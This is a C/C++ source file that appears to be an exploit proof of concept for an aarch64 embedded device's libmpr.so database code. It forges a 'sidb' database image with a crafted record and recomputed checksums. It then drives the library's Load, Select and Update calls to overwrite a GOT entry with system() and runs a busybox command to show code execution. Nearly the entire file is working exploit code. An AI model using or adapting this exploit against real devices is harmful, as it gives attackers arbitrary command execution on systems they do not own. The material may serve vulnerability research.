#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>
#include <sys/mman.h>
#include <string>
#include <unistd.h>
extern "C" int __libc_start_main(int (*)(int,char**),int,char**,void(*)(void),void(*)(void),void(*)(void),void*);
#define DELTA 0x61DE8000ULL
#define SLOT 0x42D4B0ULL
#define OFF 24
#define IDX 0x4E7Eu
#define RECSIZE 0x482F9u
#define FILESIZE 0xA00000u
#define RECBASE 0x10000u
#define BITMAP 0x4000u
#define SCANCOUNT 0x4F7Eu
static uint8_t *db; static uint64_t dbpos;
static inline void p16(uint8_t*b,uint32_t o,uint16_t v){memcpy(b+o,&v,2);} static inline void p32(uint8_t*b,uint32_t o,uint32_t v){memcpy(b+o,&v,4);} 
static uint32_t rec(uint32_t i){return RECBASE+(uint32_t)(i*RECSIZE);} 
static void putstr(uint32_t i,const uint8_t*s,uint32_t n){uint8_t*o=db+rec(i);o[0]=1;p32(db,rec(i)+4,0xffffffff);p16(db,rec(i)+8,(uint16_t)((n<<1)|1));memcpy(o+10,s,n);o[10+n]=0;} 
static int probe_main(int argc,char**argv){
 (void)argc;(void)argv; setvbuf(stdout,NULL,_IONBF,0); puts("GUEST_LOAD_BEGIN");
 dlopen("/usr/lib/aarch64-linux-gnu/libcrypto.so.3",RTLD_LAZY|RTLD_GLOBAL); dlopen("/usr/lib/aarch64-linux-gnu/libssl.so.3",RTLD_LAZY|RTLD_GLOBAL);
 const char*pre[]={"/usr/lib/libosal_uipc.so","/usr/lib/libosal_utm.so","/usr/lib/libbackup.so","/usr/lib/libSysDef.so","/usr/lib/libMWF.so","/usr/lib/libInfraMediaCommon.so","/usr/lib/libInfraFsys.so","/usr/lib/libsecvlt.so"};
 for(unsigned i=0;i<sizeof(pre)/sizeof(pre[0]);i++){void*p=dlopen(pre[i],RTLD_LAZY|RTLD_GLOBAL);printf("PRE %s %s\n",pre[i],p?"OK":dlerror());}
 void*h=dlopen("/usr/lib/libmpr.so",RTLD_LAZY|RTLD_GLOBAL); if(!h){printf("DLOPEN_FAIL %s\n",dlerror());return 2;}
 void*anchor=dlsym(h,"_ZN4sidb4LoadEjcNSt7__cxx1112basic_stringIcSt11char_traitsIcESaIcEEES5_bb"); Dl_info di; if(!anchor||!dladdr(anchor,&di)){puts("BASE_FAIL");return 3;}
 uint8_t*base=(uint8_t*)di.dli_fbase; void*systemp=dlsym(RTLD_DEFAULT,"system"); printf("BASE=%p SYSTEM=%p\n",base,systemp);
 uint8_t*want=(uint8_t*)((uintptr_t)base-DELTA);
 db=(uint8_t*)mmap(want,FILESIZE,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED_NOREPLACE,-1,0); if(db==MAP_FAILED){printf("POOL_FAIL %p\n",want);return 4;}
 uint8_t*on=(uint8_t*)mmap(NULL,0x40000,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0); if(on==MAP_FAILED)return 5;
 auto calc=(uint64_t(*)(const void*,uint32_t))(base+0x1EAD70);
 uint8_t magic[16]={0x9c,0x0c,0xdd,0x8b,0x90,0x02,0x54,0x01,0x7f,0x91,0xef,0xca,0xeb,0xe3,0xdf,0x05};
 memset(db,0,FILESIZE); memcpy(db,magic,16); p16(db,0x28,1); p32(db,0x2c,FILESIZE); p32(db,0x30,RECSIZE); p32(db,0x34,0x90); p32(db,0x38,0x95); p32(db,0x3c,0x1000); p32(db,0x40,0x1000); p32(db,0x44,3);
 uint32_t r=rec(1); db[r]=0; p16(db,r+4,2); db[r+6]=8; db[r+7]=2; p16(db,r+0xe,4); p16(db,r+0x50,0); p16(db,r+0x52,3); p16(db,r+0x54,0); p16(db,r+0x56,0); db[r+0x5c]=0;
 uint8_t got[40]; memset(got,0,sizeof got); memset(got,'A',OFF); uint64_t sys=(uintptr_t)systemp; memcpy(got+OFF,&sys,5); putstr(3,got,sizeof got);
 db[BITMAP]=(1u<<1)|(1u<<3);
 for(uint32_t i=1;i<=3;i+=2){uint32_t o=rec(i); p16(db,o+0x90,(uint16_t)(calc(db+o,0x90)%0xfff1));}
 for(uint32_t i=0;i<15;i++){uint32_t o=BITMAP+i*0x400;p32(db,0x7c00+4*i,(uint32_t)(calc(db+o,0x400)%0xfffffffb));}
 uint32_t hoff[]={0,0x7c40,0x8000,0xc000},hlen[]={0x3ffc,0x3bc,0x3ffc,0x3ffc},ckoff[]={0x3ffc,0x7ffc,0xbffc,0xfffc};
 for(int i=0;i<4;i++)p32(db,ckoff[i],(uint32_t)(calc(db+hoff[i],hlen[i])%0xfffffffb));
 void*gpd=dlsym(h,"_ZN4sidb5gp_dbE"),*gpo=dlsym(h,"_ZN4sidb8gp_onmemE"),*gds=dlsym(h,"_ZN4sidb10g_dbStatusE");
 if(!gpd||!gpo||!gds){puts("GLOB_FAIL");return 6;} *(void**)((uint8_t*)gpd)=db;*(void**)((uint8_t*)gpd+8)=db;*(void**)((uint8_t*)gpo)=on;*(void**)((uint8_t*)gpo+8)=on;((uint32_t*)gds)[0]=3;((uint32_t*)gds)[1]=3;
 void*msid=dlsym(h,"_ZN4sidb10g_msidconvE"); if(!msid){puts("MSID_FAIL");return 7;} for(int tab=0;tab<2;tab++){uint8_t*m=(uint8_t*)msid-(tab?0x463E0:0);m[0]='_';p32(m,0x7c,0x7f4d0001);m[0x80]='A';p32(m,0x80+0x7c,0x7f4d0002);p32(m,2*0x80+0x7c,0xffffffff);p32(m,3*0x80+0x7c,0xffffffff);}
 typedef int(*initfn)(void); initfn mi=(initfn)dlsym(RTLD_DEFAULT,"mcmn_init"), fi=(initfn)dlsym(RTLD_DEFAULT,"Fsys_Init");
 typedef int(*mountfn)(const char*,uint32_t,char*,const void*); mountfn fm=(mountfn)dlsym(RTLD_DEFAULT,"Fsys_Mount");
 if(!mi||!fi||!fm){puts("FSYS_SYMBOL_FAIL");return 10;}
 int mr=mi(); int ir=fi(); char drv=0; int frc=fm("/dev/mmca",0,&drv,0);
 printf("MCMN=%d FSYS_INIT=%d MOUNT=%d drive=%c\n",mr,ir,frc,drv?drv:'?');
 if(frc){puts("MOUNT_FAIL");return 11;}
 typedef uint64_t(*loadfn)(unsigned,char,std::string,std::string,bool,bool);
 loadfn lf=(loadfn)dlsym(h,"_ZN4sidb4LoadEjcNSt7__cxx1112basic_stringIcSt11char_traitsIcESaIcEEES5_bb"); if(!lf){puts("LOAD_SYM_FAIL");return 8;}
 std::string root="", rel="/PRIVATE/DATABASE/DATABASE.BIN"; uint64_t lr=lf(0x7f4d0002,'A',root,rel,0,0); printf("LOAD_RET=%llu\n",(unsigned long long)lr);
 // The image DB has root1/got3 and recsize 0x482f9.  Patch only runtime target,
 // count/bitmap and checksums; do not replace the image DB wholesale.
 uint32_t gr=3; uint8_t *grec=db+RECBASE+3*RECSIZE;
 memcpy(grec+10+OFF,&sys,5); grec[10+OFF+5]=0;
 p16(db,RECBASE+gr*RECSIZE+0x90,(uint16_t)(calc(db+RECBASE+gr*RECSIZE,0x90)%0xfff1));
 p32(db,0x44,SCANCOUNT);
 for(uint32_t i=1;i<IDX;i++)db[BITMAP+(i>>3)]|=1u<<(i&7); db[BITMAP]&=~1u;
 for(uint32_t i=0;i<15;i++){uint32_t o=BITMAP+i*0x400;p32(db,0x7c00+4*i,(uint32_t)(calc(db+o,0x400)%0xfffffffb));}
 uint32_t hoff2[]={0,0x7c40,0x8000,0xc000},hlen2[]={0x3ffc,0x3bc,0x3ffc,0x3ffc},ckoff2[]={0x3ffc,0x7ffc,0xbffc,0xfffc};
 for(int i=0;i<4;i++)p32(db,ckoff2[i],(uint32_t)(calc(db+hoff2[i],hlen2[i])%0xfffffffb));
 *(void**)((uint8_t*)gpd)=db; *(void**)((uint8_t*)gpd+8)=db; ((uint32_t*)gds)[0]=3; ((uint32_t*)gds)[1]=3; puts("DB_PATCHED");
 typedef uint64_t(*selfn)(uint32_t,uint32_t,void*,uint8_t); typedef uint64_t(*updfn)(uint32_t,const void*,uint8_t,uint8_t);
 selfn sel=(selfn)dlsym(h,"_ZN4sidb6SelectEjjPNS_10recordInfoEb"); updfn upd=(updfn)dlsym(h,"_ZN4sidb6UpdateEjRKNS_10recordInfoEbb"); if(!sel||!upd){puts("SYM_FAIL");return 9;}
 void*info=mmap(NULL,0x728,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0); memset(info,0,0x728);
 uint64_t sret=sel(0xffffffff,0x41020001,info,0); printf("SELECT_RET=%llu\n",(unsigned long long)sret); uint64_t uret=upd(0xffffffff,info,0,0); printf("UPDATE_RET=%llu\n",(unsigned long long)uret); printf("GOT64=%016llx\n",(unsigned long long)*(uint64_t*)(base+SLOT));
 typedef int(*fn_t)(uint32_t,const char*,uint32_t*,uint32_t*); fn_t fn=(fn_t)(base+0x1F2A78); uint32_t a=0,b=0; int fr=fn(1,"busybox cat /proc/self/status",&a,&b); printf("FN_RET=%d a=%u b=%u\n",fr,a,b); puts("GUEST_LOAD_END"); return 0;
}
extern "C" __attribute__((noreturn)) void entry(unsigned long*stack){__libc_start_main(probe_main,(int)stack[0],(char**)(stack+1),NULL,NULL,NULL,stack);__builtin_trap();}
extern "C" __asm__(".global _start\n.type _start, %function\n_start:\nmov x0, sp\nbl entry\nbrk #0\n");
